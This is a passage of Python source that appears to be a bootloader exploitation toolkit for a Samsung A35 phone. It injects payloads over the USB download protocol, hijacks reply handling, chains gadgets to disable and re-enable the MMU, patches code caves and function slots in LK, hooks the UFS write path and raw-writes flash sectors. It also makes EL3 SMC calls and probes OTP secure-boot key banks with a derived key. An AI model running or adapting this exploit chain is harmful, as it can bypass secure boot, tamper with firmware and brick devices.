        print(f"{tag} arm transport ended: {type(exc).__name__}: {exc}",
              flush=True)
        return frames
    if reply[:4] != b"\x66\x00\x00\x00":
        frames.append(reply)
    return _poll_frames(session, nframes, tag, frames)


def _poll_frames(session, nframes, tag="[s2]", frames=()):
    """Poll pkt(102,0) until the armed payload's frames arrive (40 x 0.5 s)."""
    frames = list(frames)
    attempts = 0
    read_errors = 0
    triggered = bool(frames)
    while len(frames) < nframes:
        if not triggered:
            if attempts:
                time.sleep(0.5)
            try:
                session.d.out(pkt(102, 0), timeout=5000)
            except Exception as exc:
                print(f"{tag} trigger write failed: "
                      f"{type(exc).__name__}: {exc}", flush=True)
                break
            triggered = True
        try:
            frame = session.d.inp(8, timeout=3000 if not frames else 20000)
        except Exception as exc:
            if "Cannot configure port" in str(exc) and read_errors < 3:
                read_errors += 1
                print(f"{tag} transient COM reconfigure error, retrying read",
                      flush=True)
                time.sleep(0.3)
                continue
            print(f"{tag} read stopped after {len(frames)} frames "
                  f"({attempts} trigger attempts): "
                  f"{type(exc).__name__}: {exc}", flush=True)
            break
        if not frames and frame[:4] == b"\x66\x00\x00\x00":
            attempts += 1
            triggered = False
            if attempts >= 40:
                print(f"{tag} hijack never fired (only normal replies)",
                      flush=True)
                break
            print(f"{tag} normal reply first - re-triggering", flush=True)
            continue
        frames.append(frame)
    return frames


def action_live_identity(port, trace=False, resume=False,
                         expected_version="A356EXXUBEZJ2"):
    """Read-only live identity preflight: OTP baseline + LK build version.

    Calls only read-only OTP selectors 0x101/0x112/0x113 (no writes) and
    reads the LK build-version string from 0xf49544fd.  Fails closed if the
    version differs from `expected_version` or any selector is non-zero.
    """
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    code = payloads.live_identity_payload()
    print(f"[id] live identity payload {len(code)}B", flush=True)
    try:
        reply = session.boot_payload(code)
    except Exception as exc:
        print(f"[id] staging failed: {type(exc).__name__}: {exc}", flush=True)
        return 1
    frames = []
    if reply and reply[:4] != b"\x66\x00\x00\x00":
        frames.append(reply)
    frames = _poll_frames(session, 6, tag="[id]", frames=frames)
    values = [int.from_bytes(f, "little") for f in frames]
    if len(values) != 6 or values[0] != payloads.LIVE_ID_MAGIC:
        print(f"[id] FAIL - got {len(values)}/6 frames", flush=True)
        return 1
    otp = values[1:4]
    version = b"".join(v.to_bytes(8, "little") for v in values[4:6])
    ver = version.split(b"\0", 1)[0].decode("ascii", "replace")
    print(f"[id] OTP read selectors 0x101/0x112/0x113 = "
          f"{[hex(v) for v in otp]}", flush=True)
    print(f"[id] live LK version = {ver!r} (expect {expected_version!r})",
          flush=True)
    ok = all(v == 0 for v in otp) and ver == expected_version
    print(f"[id] {'PASS - unfused baseline + matching BL version' if ok else 'FAIL - FAIL CLOSED'}"
          , flush=True)
    return 0 if ok else 1


def action_otp_selectors(port, trace=False, resume=False,
                         sels=payloads.OTP_READ_SELECTORS, tag="[otp]"):
    """Read-only OTP selector fingerprint (x0..x3 for zero-arg read selectors).

    Only calls read-class selectors with x2=x3=0; no DRAM pointer is passed
    to EL3 and 0x1003 (OTP_SW_BLOCK enable) is excluded.
    """
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    code = payloads.otp_read_payload(sels)
    nframes = 1 + 4 * len(sels)
    print(f"{tag} {len(sels)} zero-arg read selectors, {nframes} frames",
          flush=True)
    try:
        reply = session.boot_payload(code)
    except Exception as exc:
        print(f"{tag} staging failed: {type(exc).__name__}: {exc}", flush=True)
        return 1
    frames = []
    if reply and reply[:4] != b"\x66\x00\x00\x00":
        frames.append(reply)
    frames = _poll_frames(session, nframes, tag=tag, frames=frames)
    values = [int.from_bytes(f, "little") for f in frames]
    if len(values) != nframes or values[0] != int.from_bytes(b"OTPFPRNT", "little"):
        print(f"{tag} FAIL - got {len(values)}/{nframes} frames", flush=True)
        return 1
    for i, sel in enumerate(sels):
        regs = values[1 + 4 * i:5 + 4 * i]
        print(f"{tag} sel={sel:#07x} x0={regs[0]:#x} x1={regs[1]:#x} "
              f"x2={regs[2]:#x} x3={regs[3]:#x}", flush=True)
    print(f"{tag} PASS - read-only fingerprint complete, nothing written",
          flush=True)
    return 0


def action_otp_fingerprint(port, trace=False, resume=False):
    """18 zero-arg read selectors confirmed on A35 LK."""
    return action_otp_selectors(port, trace, resume,
                                payloads.OTP_READ_SELECTORS, "[otp]")


# Dec-2026 BL (A356EXXSDEZL1) adds OTP selectors 0x18 / 0x116
# (BAN_ROM_SEC_BOOT_KEY2 program/read), proving a second secure-boot key
# bank exists in A35 EL3.  Read-class selectors 0x114/0x115/0x116 are safe
# zero-arg probes for that bank's state (no DRAM pointer, no writes).
KEY2_READ_SELECTORS = (0x100, 0x101, 0x102, 0x114, 0x115, 0x116)


def action_otp_key2_probe(port, trace=False, resume=False):
    """Read-only probe of ROM_SEC_BOOT_KEY2 bank (0x114/0x115/0x116)."""
    return action_otp_selectors(port, trace, resume,
                                KEY2_READ_SELECTORS, "[key2]")


def action_otp_read_sweep(port, trace=False, resume=False):
    """Read-only sweep of all 0x100..0x11f read-class selectors (x2=x3=0)."""
    return action_otp_selectors(port, trace, resume,
                                tuple(range(0x100, 0x120)), "[otpsweep]")


def action_otp_key2_check(port, keys=Path("keys-test"), trace=False):
    """Read-only SMC 0x114 CHECK of bank 2 with our derived otp_data.

    Passes the exact 0xa0-byte `otp_data` struct (key, key_len=0x20, CRC32)
    to `CMD_C_ROM_SEC_BOOT_KEY2` (0x114) at 0xE0002000.  Check never fuses,
    but note a synthetic-key 0x100 check on bank 1 crashed EL3 once, so EL3
    may fault; worst case the phone wedges and needs a reboot.
    """
    import key2
    keys = Path(keys).resolve()
    key = key2.fuse_key(keys)
    otp = bytearray(0xA0)
    otp[0:32] = key
    struct.pack_into("<II", otp, 0x80, 32, zlib.crc32(key) & 0xFFFFFFFF)
    otp = bytes(otp)
    print(f"[key2chk] derived fuse_key={key[:8].hex()}... "
          f"crc32={zlib.crc32(key) & 0xFFFFFFFF:#x}", flush=True)

    sels = [(0x114, 0xE0002000)]
    code = payloads.otp_read_payload(sels)
    nframes = 1 + 4 * len(sels)
    session = Session(port, trace)
    session.handshake()
    print(f"[key2chk] staging 0xa0 otp_data at 0xe0002000 + "
          f"{len(code)}B check payload", flush=True)
    try:
        reply = session.boot_payload(code, extra=[(0xE0002000, otp)])
    except Exception as exc:
        print(f"[key2chk] staging failed: {type(exc).__name__}: {exc}",
              flush=True)
        return 1
    frames = []
    if reply and reply[:4] != b"\x66\x00\x00\x00":
        frames.append(reply)
    frames = _poll_frames(session, nframes, tag="[key2chk]", frames=frames)
    values = [int.from_bytes(f, "little") for f in frames]
    if len(values) != nframes or values[0] != int.from_bytes(b"OTPFPRNT", "little"):
        print(f"[key2chk] FAIL - got {len(values)}/{nframes} frames", flush=True)
        return 1
    regs = values[1:5]
    print(f"[key2chk] sel=0x114 x0={regs[0]:#x} x1={regs[1]:#x} "
          f"x2={regs[2]:#x} x3={regs[3]:#x}", flush=True)
    meaning = {
        0x0: "OUR KEY MATCHES A FUSED BANK-2 KEY (unexpected)",
        0x30213: "RV_OTP_CHECK_KEY_CMP_FAIL (bank 2 has a different key)",
        0x30214: "RV_OTP_CHECK_KEY_NOT_FUSED (bank 2 blank - expected)",
        0x3023A: "capability/info word, not an otp_data-based verdict",
    }.get(regs[0], "unknown EL3 return")
    print(f"[key2chk] {meaning}", flush=True)
    print("[key2chk] PASS - read-only CHECK, nothing written", flush=True)
    return 0


def action_text_blk_probe(port, trace=False):
    """Text stage-2 probe: copy code into LK text, re-enable the MMU, blk_bread.

    The MMU-off reply payload copies stage-2 code into the LK text padding at
    0xf493c980 (RO+X at EL1), cleans caches, re-enables the MMU via the
    MMU_ENABLE gadget (0xf481db4c) and jumps to it.  Stage-2 sends
    "S2ALIVE!", SCTLR_EL1, TTBR0_EL1, TCR_EL1 over USB TX, calls
    blk_bread(0xc5400000, 0, 0x14000, 0x200) and then sends the status plus
    four qwords of the buffer.

    Read-only: no flash write, no OTP, no fuse.
    """
    session = Session(port, trace)
    session.handshake()
    stage2 = payloads.stage2_block_probe()
    payload = payloads.text_stage_payload(stage2)
    print(f"[s2] stage2 {len(stage2)}B at {payloads.TEXT_STAGE2_ADDR:#x}; "
          f"writer payload {len(payload)}B", flush=True)
    frames = _stage_and_stream(session, payload, 9)
    for idx, frame in enumerate(frames):
        value = int.from_bytes(frame, "little")
        label = {0: "magic", 1: "sctlr_el1", 2: "ttbr0_el1", 3: "tcr_el1",
                 4: "blk_bread status"}.get(idx, f"data[{idx - 5}]")
        print(f"[s2] frame {idx} {label}: {frame.hex(' ')}  "
              f"u64={value:#018x}", flush=True)
    if not frames or frames[0] != b"S2ALIVE!":
        print("[s2] FAIL - stage-2 did not report alive", flush=True)
        return 1
    sctlr = int.from_bytes(frames[1], "little") if len(frames) > 1 else 0
    print(f"[s2] stage-2 alive; sctlr_el1.M={sctlr & 1} (expect 1); "
          f"frames {len(frames)}/9", flush=True)
    if len(frames) < 9:
        print("[s2] incomplete - blk_bread may not have returned", flush=True)
        return 1
    status = int.from_bytes(frames[4], "little")
    data = b"".join(frames[5:9])
    print(f"[s2] blk_bread status={status:#x} data={data.hex(' ')}",
          flush=True)
    local = (Path(__file__).resolve().parent.parent / "firmware" /
             "sboot.bin")
    if local.is_file():
        expected = local.read_bytes()[:32]
        print(f"[s2] vs local sboot.bin head: "
              f"{'MATCH' if data == expected else 'MISMATCH'}")
    return 0


BOOTROM_CANDIDATES = (
    0x02020000, 0x020200A4, 0x02020128, 0x02021000,
    0x02022000, 0x02024000, 0x02010000, 0x02000000,
    0xF4800000, 0xF4CA889C, 0x1000B000, 0x10008000,
    0x10000000, 0x0E000000,
    # BootROM/secure region at EL1 is expected to fault; probe last.
    0x00000000, 0x00000100, 0x00001000, 0x00002000,
)


def action_mem_probe(port, trace=False, addrs=BOOTROM_CANDIDATES):
    """Single MMU-on stage-2 read-only probe of candidate BootROM/BL1 addresses."""
    session = Session(port, trace)
    session.handshake()
    stage2 = payloads.stage2_mem_probe(addrs)
    payload = payloads.text_stage_payload(stage2)
    print(f"[mprobe] {len(addrs)} addresses, stage2 {len(stage2)}B", flush=True)
    frames = _stage_and_stream(session, payload, 1 + len(addrs), tag="[mprobe]")
    if not frames or frames[0] != b"S2MPROBE":
        print("[mprobe] FAIL - no magic", flush=True)
        return 1
    for addr, frame in zip(addrs, frames[1:]):
        val = int.from_bytes(frame, "little") if frame else None
        txt = "".join(chr(b) if 32 <= b < 127 else "." for b in frame)
        print(f"[mprobe] {addr:#010x}: "
              f"{frame.hex(' ') if frame else 'NONE':<23} "
              f"{'u64=' + hex(val) if val is not None else ''}  {txt}",
              flush=True)
    return 0


def action_sip_key_probe(port, sel=7, smc=0xC200101D, trace=False):
    """Single read-like SMC 0xc200101d probe with harx.bin's exact ABI."""
    sels = (f"0xc200101d w1={sel:#x}",)
    session = Session(port, trace)
    session.handshake()
    code = payloads.sip_key_probe(smc=smc, sel=sel)
    nframes = 30
    print(f"[sip] SMC {smc:#x} w1={sel:#x}, 0xc0 buffer @0xe0002000, "
          f"{len(code)}B payload, {nframes} frames", flush=True)
    try:
        reply = session.boot_payload(code)
    except Exception as exc:
        print(f"[sip] staging failed: {type(exc).__name__}: {exc}", flush=True)
        return 1
    frames = []
    if reply and reply[:4] != b"\x66\x00\x00\x00":
        frames.append(reply)
    frames = _poll_frames(session, nframes, tag="[sip]", frames=frames)
    for idx, frame in enumerate(frames[:8]):
        print(f"[sip] frame {idx}: {frame.hex(' ')} "
              f"u64={int.from_bytes(frame, 'little'):#018x}", flush=True)
    if not frames or frames[0] != b"SIPKEY!!":
        print(f"[sip] FAIL - got {len(frames)}/{nframes} frames (EL3 may have faulted)",
              flush=True)
        return 1
    regs = [int.from_bytes(f, "little") for f in frames[1:6]]
    print(f"[sip] x0={regs[0]:#x} x1={regs[1]:#x} x2={regs[2]:#x} "
          f"x3={regs[3]:#x} x4={regs[4]:#x}", flush=True)
    buf = b"".join(frames[6:])
    if any(buf):
        print(f"[sip] nonzero buffer ({len(buf)}B):", flush=True)
        for off in range(0, len(buf), 16):
            chunk = buf[off:off + 16]
            txt = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            print(f"[sip]  +{off:#04x}: {chunk.hex(' '):<47} {txt}", flush=True)
    else:
        print("[sip] returned buffer all zeros", flush=True)
    print("[sip] PASS - single SMC complete, no OTP write, no flash", flush=True)
    return 0


def action_bl0_info(port, trace=False):
    """Single-session read of BL1 BSS 0x02020000..0x02020200 (read-only).

    Extracts the BootROM dispatcher pointer at 0x020200a4 initialized by BL0
    before BL1 starts, plus BL1's other API/context pointers and strings.
    """
    session = Session(port, trace)
    session.handshake()
    data = session.read_mem(0x02020000, 0x200)
    for off in range(0, len(data), 16):
        chunk = data[off:off + 16]
        txt = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print(f"[bl0] {0x02020000 + off:#x}: {chunk.hex(' '):<47} {txt}",
              flush=True)
    ptrs = (0x0c, 0x2c, 0x64, 0xa4, 0x120, 0x124, 0x128)
    print("[bl0] pointers:",
          {f"{0x02020000 + o:#x}": hex(struct.unpack_from("<I", data, o)[0])
           for o in ptrs}, flush=True)
    return 0


def action_unlock_state(port, trace=False):
    """Read-only OEM-unlock flag from LK's dormant get_oem_unlock_val(1)."""
    session = Session(port, trace)
    session.handshake()
    stage2 = payloads.stage2_unlock_probe()
    payload = payloads.text_stage_payload(stage2)
    print(f"[unlk] stage2 {len(stage2)}B, writer {len(payload)}B", flush=True)
    frames = _stage_and_stream(session, payload, 6, tag="[unlk]")
    for idx, frame in enumerate(frames):
        print(f"[unlk] frame {idx}: {frame.hex(' ')} "
              f"u64={int.from_bytes(frame, 'little'):#018x}", flush=True)
    if not frames or frames[0] != b"S2UNLK!!":
        print("[unlk] FAIL - stage-2 did not report alive", flush=True)
        return 1
    sctlr = int.from_bytes(frames[1], "little")
    val = int.from_bytes(frames[4], "little") if len(frames) > 4 else None
    part = int.from_bytes(frames[5], "little") if len(frames) > 5 else None
    print(f"[unlk] sctlr_el1.M={sctlr & 1}; get_oem_unlock_val(1) = "
          f"{val if val is None else hex(val)}; "
          f"part_lookup('PERSISTENT') = {part if part is None else hex(part)}",
          flush=True)
    return 0


def action_text_write_probe(port, trace=False, part_name=b"fmp_selftest",
                            resume=False):
    """Text stage-2 single-sector blk_bwrite -> blk_bread -> restore probe.

    Target is a disposable 1-block PIT partition (default `fmp_selftest`),
    derived from the runtime PIT: sector = start_block * 8 (PIT blocks are
    4096 bytes, block I/O `start` is in 512-byte sectors and `count` is in
    BYTES).  The stage-2 reads the
    original sector, writes a 32-byte pattern + 0xA5 filler, reads it back,
    compares, and writes the saved original back and verifies the restore.

    No OTP, no fuse, never writes CACHE/bootloader.
    """
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
        session.pit = b""
        session.read_pit()
    else:
        session = Session(port, trace)
        session.handshake()
    parts = pit_info.parse(session.pit, strict=False)
    target = next((p for p in parts if p["name"].encode() == part_name), None)
    if target is None:
        print(f"[s2w] partition {part_name!r} not in PIT", flush=True)
        return 1
    if target["blocks"] < 1 or target["lun"] != 0:
        print(f"[s2w] unsafe target {target}", flush=True)
        return 1
    start = target["start"] * 8
    print(f"[s2w] target {part_name.decode()}: lun={target['lun']} "
          f"sector={start:#x} count=0x200 bytes (1 sector), restore enabled", flush=True)
    stage2 = payloads.stage2_write_probe(start=start, count=0x200)
    payload = payloads.text_stage_payload(stage2)
    print(f"[s2w] stage2 {len(stage2)}B at {payloads.TEXT_STAGE2_ADDR:#x}; "
          f"writer payload {len(payload)}B", flush=True)
    frames = _stage_and_stream(session, payload, 16, tag="[s2w]")
    for idx, frame in enumerate(frames):
        print(f"[s2w] frame {idx:2}: {frame.hex(' ')}  "
              f"u64={int.from_bytes(frame, 'little'):#018x}", flush=True)
    if len(frames) < 16 or frames[0] != b"S2WRITE!":
        print(f"[s2w] FAIL - got {len(frames)}/16 frames", flush=True)
        return 1
    statuses = [int.from_bytes(frames[i], "little") for i in (1, 6, 7, 12, 13)]
    original = b"".join(frames[2:6])
    readback = b"".join(frames[8:12])
    restored = frames[14]
    match = int.from_bytes(frames[15], "little") & 0xffffffff
    print(f"[s2w] statuses (read,write,readback,restore,verify) = "
          f"{[hex(s) for s in statuses]}", flush=True)
    print(f"[s2w] original={original.hex(' ')} readback={readback.hex(' ')} "
          f"match={match} restored={restored.hex(' ')}", flush=True)
    ok = (all(s == 0 for s in statuses)
          and readback == payloads.WRITE_PATTERN
          and match == 1
          and restored == original[:8])
    print(f"[s2w] {'PASS - MMU-on block write proven and restored' if ok else 'FAIL'}"
          , flush=True)
    return 0 if ok else 1


def action_text_flash_test(port, trace=False, part_name=b"fmp_selftest",
                           resume=False):
    """MMU-on stage-2 flash engine test on a disposable PIT partition.

    Builds a 7-op table for the given 1-block partition (save original,
    four verified 0x200-byte writes, restore, read-only compare, terminator),
    stages the pattern and op table in RAM, runs the MMU-on stage-2 flash
    engine from LK text, and checks every status/mismatch frame.

    Safe: only the disposable partition is touched, and it is restored.
    No OTP, no fuse, never CACHE or bootloader.
    """
    FLAG_VERIFY, FLAG_CMP, FLAG_SAVE = 1, 2, 4
    session = Session.__new__(Session) if resume else None
    if resume:
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
        session.pit = b""
        session.read_pit()
    else:
        session = Session(port, trace)
        session.handshake()
    parts = pit_info.parse(session.pit, strict=False)
    target = next((p for p in parts if p["name"].encode() == part_name), None)
    if target is None or target["lun"] != 0 or target["blocks"] < 1:
        print(f"[s2f] unsafe/missing target {part_name!r}: {target}",
              flush=True)
        return 1
    sector = target["start"] * 8
    size = target["blocks"] * 0x1000
    if size != 0x1000 or (sector & 7):
        print(f"[s2f] unexpected geometry for {part_name.decode()}: "
              f"sector={sector:#x} size={size:#x}", flush=True)
        return 1
    ops = [(sector, size, FLAG_SAVE, payloads.FLASH_SAVE_BUF)]
    for i in range(4):
        ops.append((sector + i * 2, 0x200, FLAG_VERIFY,
                    payloads.FLASH_DATA_BASE + i * 0x200))
    ops.append((sector, size, FLAG_VERIFY, payloads.FLASH_SAVE_BUF))
    ops.append((sector, size, FLAG_CMP, payloads.FLASH_SAVE_BUF))
    ops.append((0, 0, 0, 0))
    pattern = bytes((i * 37 + 11) & 0xFF for i in range(size))
    op_blob = b"".join(struct.pack("<QIIQII", *o, 0, 0) for o in ops)
    stage2 = payloads.stage2_flash_engine()
    payload = payloads.text_stage_payload(stage2)
    want = [int.from_bytes(b"S2FLASH!", "little")]
    for _start, _count, flags, _data in ops[:-1]:
        if flags & FLAG_SAVE:
            want.append(0)
        elif flags & FLAG_CMP:
            want.extend((0, 0))
        else:
            want.extend((0, 0, 0))
    want.append(len(ops) - 1)
    print(f"[s2f] {part_name.decode()}: sector={sector:#x} size={size:#x}; "
          f"stage2 {len(stage2)}B, {len(ops)-1} ops, {len(want)} frames",
          flush=True)
    frames = _stage_and_stream(session, payload, len(want), tag="[s2f]",
                               extra=[(payloads.FLASH_DATA_BASE, pattern),
                                      (payloads.FLASH_OP_TABLE, op_blob)])
    values = [int.from_bytes(f, "little") for f in frames]
    for idx, (got, exp) in enumerate(zip(values, want)):
        print(f"[s2f] frame {idx:2}: {got:#018x} "
              f"{'OK' if got == exp else f'WANT {exp:#018x} FAIL'}",
              flush=True)
    ok = values == want
    print(f"[s2f] {'PASS - MMU-on flash engine verified and restored' if ok else 'FAIL'}"
          f" ({len(frames)}/{len(want)} frames)", flush=True)
    return 0 if ok else 1


def action_smp_text_hook(port, trace=False, resume=False):
    """Install text-resident SMP getter wrapper and verify it MMU-on.

    The MMU-off writer copies a BTI+PAC wrapper (64 B) into LK text at
    0xf493c980, patches [0xf4f00690] to it, flushes caches, re-enables the
    MMU and runs a verifier (0xf493ca00) that calls the wrapper with the
    worker ABI (x0 = job ptr, w1 = 0) and streams 7 frames:
      "SMPTEXT!", marker, SCTLR_EL1, DAIF, CurrentEL, w0 (0x1234), slot.
    RAM-only and reversible by reboot; no OTP, no fuse.
    """
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    wrapper = payloads.smp_text_wrapper_code()
    stage2 = payloads.smp_text_verify_stage2()
    payload = payloads.text_smp_install_payload(wrapper, stage2)
    print(f"[smpt] wrapper {len(wrapper)}B @ {payloads.SMP_TEXT_DEST:#x}, "
          f"verifier {len(stage2)}B @ {payloads.SMP_TEXT_VERIFY_ADDR:#x}, "
          f"slot {payloads.SMP_GETTER_SLOT:#x}", flush=True)
    frames = _stage_and_stream(session, payload, 7, tag="[smpt]")
    values = [int.from_bytes(f, "little") for f in frames]
    magic = int.from_bytes(b"SMPTEXT!", "little")
    for idx, value in enumerate(values):
        extra = (f" {value.to_bytes(8, 'little')!r}" if idx == 0 else "")
        print(f"[smpt] frame {idx}: {value:#018x}{extra}", flush=True)
    ok = (values[:1] == [magic] and len(values) == 7
          and values[1] == 0x1337C0DE and values[5] == 0x1234
          and values[6] == payloads.SMP_TEXT_DEST)
    print(f"[smpt] {'PASS - text-resident SMP wrapper verified MMU-on' if ok else 'FAIL'}"
          f" ({len(values)}/7 frames)", flush=True)
    return 0 if ok else 1


def action_text_dev_probe(port, trace=False, resume=False):
    """Read-only multi-dev blk_bread probe to verify dev == PIT lun mapping.

    Reads 512 bytes from (dev=0, sector=0x14000 BOOTLOADER), (dev=1, 0 FLD),
    (dev=4, 0 LDFW) and (dev=4, 0x4000 TZSW), compares the first 32 bytes
    with the prepared re-signed BL images / local sboot.bin.  No writes.
    """
    import fuse_client
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    bl = fuse_client.load_bl(
        HERE.parent / "work" / "BL_stock_RESIGNED.tar.md5")
    sboot = (HERE.parent / "firmware" / "sboot.bin").read_bytes()[:32]
    # Device is stock/unfused: FLD matches stock fld.bin; our re-signed fld.bin
    # differs at +4 (CRC) because of the new ST1 signature.
    stock_fld = (HERE.parent / "firmware" / "bl_zj2" / "fld.bin").read_bytes()[:32]
    targets = [(0, 0x14000, "BOOTLOADER", sboot),
               (1, 0, "FLD/fld.bin (stock)", stock_fld),
               (4, 0, "LDFW/ldfw.img", bl["ldfw.img"][:32]),
               (4, 0x4000, "TZSW/tzsw.img", bl["tzsw.img"][:32])]
    stage2 = payloads.stage2_dev_probe([(d, s) for d, s, _, _ in targets])
    payload = payloads.text_stage_payload(stage2)
    print(f"[devs] stage2 {len(stage2)}B, 4 reads, "
          f"{1 + 5 * len(targets)} frames", flush=True)
    frames = _stage_and_stream(session, payload, 1 + 5 * len(targets),
                               tag="[devs]")
    values = [int.from_bytes(f, "little") for f in frames]
    magic = int.from_bytes(b"S2DEVS!!", "little")
    ok = values[:1] == [magic] and len(values) == 1 + 5 * len(targets)
    for i, (dev, start, name, expect) in enumerate(targets):
        off = 1 + 5 * i
        status = values[off] if len(values) > off else -1
        got = b"".join(v.to_bytes(8, "little")
                       for v in values[off + 1:off + 5])
        match = (status == 0 and got == expect)
        ok &= match
        print(f"[devs] dev={dev} sector={start:#x} {name:<16} "
              f"status={status:#x} {'MATCH' if match else 'MISMATCH'} "
              f"got={got.hex(' ')}", flush=True)
    print(f"[devs] {'PASS - dev == PIT lun confirmed' if ok else 'FAIL'}",
          flush=True)
    return 0 if ok else 1


def action_install_hook(port, trace=False):
    """Install a wrapper at sd0+0xc0, then trigger it with a stock UH rewrite."""
    session = Session(port, trace)
    session.handshake()
    uh = session.part(b"UH")
    uh_data = (Path(__file__).resolve().parent.parent / "firmware" /
               "bl_zj2" / "uh.bin").read_bytes()
    print(f"[hook] UH partition {uh}, {len(uh_data):#x} stock bytes", flush=True)
    wrapper = payloads.asm(payloads.wrap_marker(CODE_CAVE))
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, SUBMIT_SLOT,
                               struct.pack("<Q", CODE_CAVE))
    cursor = session.write_mem(cursor, CODE_CAVE, wrapper)
    print(f"[hook] installed at {CODE_CAVE:#x}, "
          f"slot {SUBMIT_SLOT:#x} patched", flush=True)
    ret = session.put(len(uh_data), uh, 0, head=uh_data)
    print(f"[hook] stock UH rewrite returned {ret:#x}", flush=True)
    if ret == 0x5A5A:
        print("[hook] PASS - wrapper executed in the UFS submit path "
              "(return value tampered to 0x5a5a)")
    else:
        print("[hook] wrapper not observed (expected 0x5a5a from the hook)")
    return 0


def action_slot_names(port, trace=False):
    """Find sd0's slot index by dumping all device-node names."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.slot_names())
    print(f"[names] payload {len(code)} bytes, arming", flush=True)
    session.boot_payload(code)
    frames = []
    for attempt in range(8):
        try:
            session.d.out(pkt(102, 0), timeout=5000)
            frame = session.d.inp(8, timeout=5000)
        except Exception as exc:
            print(f"[names] transport ended: {type(exc).__name__}")
            break
        if not frames and frame[:4] == b"\x66\x00\x00\x00":
            continue
        frames.append(frame)
    for index, frame in enumerate(frames):
        text = frame.split(b"\0", 1)[0]
        print(f"  slot {index}: {frame.hex(' ')}  {text!r}")
    return 0


def action_patch_registration(port, trace=False):
    """Point sd0's registration at the code cave, then trigger with a stock
    UH rewrite.  If the wrapper runs, the commit reply should read 0x5a5a."""
    session = Session(port, trace)
    session.handshake()
    uh = session.part(b"UH")
    uh_data = (Path(__file__).resolve().parent.parent / "firmware" /
               "bl_zj2" / "uh.bin").read_bytes()
    patch = bytes.fromhex("a8 25 00 f0") + bytes.fromhex("08 01 00 91")
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, 0xF482B124, patch[:4])
    cursor = session.write_mem(cursor, 0xF482B130, patch[4:])
    print("[reg] registration patch applied", flush=True)
    ret = session.put(len(uh_data), uh, 0, head=uh_data)
    print(f"[reg] stock UH rewrite returned {ret:#x}", flush=True)
    if ret == 0x5A5A:
        print("[reg] PASS - wrapper executed in the UFS submit path")
    else:
        print("[reg] wrapper return not propagated")
    return 0


def action_otp_state(port, trace=False, resume=False):
    """Read-only OTP key-state check (SMC selector 0x100, no write)."""
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    code = payloads.asm(payloads.OTP_STATE)
    key = bytes(range(0x20))  # dummy key, only used for the compare
    ctx = bytearray(0x110)
    for off, value in ((0x10, MMU_DISABLE), (0x78, LDP_BR_X2), (0xF0, LDP_BR_X2),
                       (0xF8, STACK_ADDR), (0x100, CLEAN_DCACHE),
                       (0x108, SPSR_EL1H_MASKED)):
        struct.pack_into("<Q", ctx, off, value)
    stack = struct.pack("<QQ", 0, OUT_BASE) + bytes(0x10)
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, 0xC5400000, key)
    cursor = session.write_mem(cursor, CTX_ADDR, bytes(ctx))
    cursor = session.write_mem(cursor, STACK_ADDR, stack)
    cursor = session.write_mem(cursor, REPLY_PTR,
                               struct.pack("<Q", CTX_ADDR)[:6])
    session.reset_cursor()
    print("[otp] arm trampoline", flush=True)
    try:
        session.write_mem(0, TX_TRAMPOLINE,
                          struct.pack("<Q", CONTEXT_RESTORE), raw=True)
    except Exception:
        pass
    session.d.port.close()
    trigger = SerialDev(port)
    for _ in range(8):
        try:
            trigger.out(pkt(102, 0), timeout=5000)
            data = trigger.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[otp] transport ended: {type(exc).__name__}")
            return 1
        if data[:4] == b"\x66\x00\x00\x00":
            continue
        value = struct.unpack("<Q", data)[0]
        print(f"[otp] check 0x100 returned {value:#x}")
        meaning = {0: "valid key", 0x3000213: "invalid key",
                   0x3000214: "not programmed yet"}.get(value, "unknown")
        print(f"[otp] -> {meaning}")
        return 0
    print("[otp] no result")
    return 1


def action_scan_key(port, trace=False, values=None, mask32=False):
    """Scan LK BSS at runtime for key representations or explicit values."""
    if values:
        patterns = [bytes.fromhex(v) for v in values.split(",")]
        labels = [f"value {v}" for v in values.split(",")]
    else:
        fld_path = Path(__file__).resolve().parent.parent / "firmware" / "bl_zj2" / "fld.bin"
        fld = fld_path.read_bytes()
        size = struct.unpack_from("<I", fld, 0)[0] * 512
        foot = size - 2360
        ree_x = fld[foot + 624 + 20:foot + 624 + 68]
        ree_y = fld[foot + 624 + 88:foot + 624 + 136]
        patterns = [ree_x[:8], ree_x[::-1][:8], ree_y[:8]]
        labels = ["x BE", "x LE-limbs", "y BE"]
    print("[scan] patterns: " + ", ".join(
        f"{label}={pat.hex()}" for label, pat in zip(labels, patterns)), flush=True)

    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.scan_keys(patterns, mask32=mask32))
    session.boot_payload(code)
    print("[scan] armed - run: a35_exec.py scan-trigger", flush=True)
    return 0


def action_scan_trigger(port, trace=False):
    """Trigger the armed scanner and decode the tagged hits."""
    labels = ["x BE", "x LE-limbs", "y BE"]
    s = SerialDev(port)
    for _ in range(30):
        try:
            s.out(pkt(102, 0), timeout=5000)
            frame = s.inp(8, timeout=5000)
        except Exception as exc:
            print(f"[scan] stopped: {type(exc).__name__}")
            return 1
